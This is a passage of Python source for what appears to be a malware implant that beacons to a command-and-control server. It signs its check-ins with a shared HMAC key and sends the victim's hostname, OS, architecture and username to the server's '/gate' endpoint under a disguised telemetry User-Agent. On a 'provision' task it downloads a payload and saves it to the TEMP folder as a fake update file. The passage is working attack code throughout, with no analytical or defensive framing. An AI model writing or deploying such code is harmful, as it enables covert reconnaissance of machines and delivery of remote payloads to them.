def agent_id():
    raw = (socket.gethostname() + "|" + os.getenv("USERNAME", "user")).encode()
    return hashlib.md5(raw).hexdigest()[:12]

def sign(action, aid):
    msg = f"{CAMPAIGN}:{action}:{aid}".encode()
    return hmac.new(SHARED_KEY.encode(), msg, hashlib.sha256).hexdigest()

def call(action, aid, extra=None):
    body = {
        "campaign": CAMPAIGN,
        "agent": aid,
        "action": action,
        "sig": sign(action, aid),
    }
    if extra:
        body.update(extra)

    req = urllib.request.Request(
        C2 + "/gate",
        data=json.dumps(body).encode(),
        headers={
            "Content-Type": "application/json",
            "User-Agent": "svc-telemetry/1.4",
        },
    )
    with urllib.request.urlopen(req, timeout=8) as r:
        return json.loads(r.read().decode())

def collect():
    return {
        "host": platform.node(),
        "os": platform.platform(),
        "arch": platform.machine(),
        "user": os.getenv("USERNAME", "user"),
    }

def apply_task(aid, task):
    if task == "provision":
        resp = call("provision", aid)
        payload = resp.get("payload", "")
        out = os.path.join(os.getenv("TEMP", "."), "svc_update.bin")
        with open(out, "w") as fh:
            fh.write(payload)
        return out
    return None

def main():
    aid = agent_id()
    try:
        resp = call("checkin", aid, collect())
    except Exception as e:
        sys.stderr.write(f"check-in failed: {e}\n")
        return 1

    task = resp.get("task", "idle")
    apply_task(aid, task)
    time.sleep(2)
    return 0
